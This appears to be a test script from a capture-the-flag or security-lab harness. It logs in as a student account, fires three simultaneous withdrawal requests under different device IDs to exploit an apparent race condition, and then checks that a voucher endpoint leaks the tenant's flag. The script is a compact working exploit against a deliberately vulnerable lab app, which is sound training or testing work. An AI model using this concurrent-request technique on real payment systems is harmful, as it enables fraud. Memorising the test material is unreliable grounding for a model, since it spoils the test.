import { assert, type Ctx } from '../../cli/harness.ts';

export default async function intended(ctx: Ctx) {
  const c = await ctx.enter('u_student1');
  assert((await c.get('/workbench')).status === 200, 'workbench page renders');
  await Promise.all(
    [1, 2, 3].map((i) =>
      c.req('/api/withdraw', {
        method: 'POST',
        headers: { 'x-device-id': 'd' + i },
        body: JSON.stringify({ amount: 100 }),
      }),
    ),
  );
  const r = await c.post('/api/voucher', {});
  assert(
    r.text.includes(ctx.flag('u_student1')),
    'exploit must reveal this tenant flag: ' + r.text.slice(0, 600),
  );
}
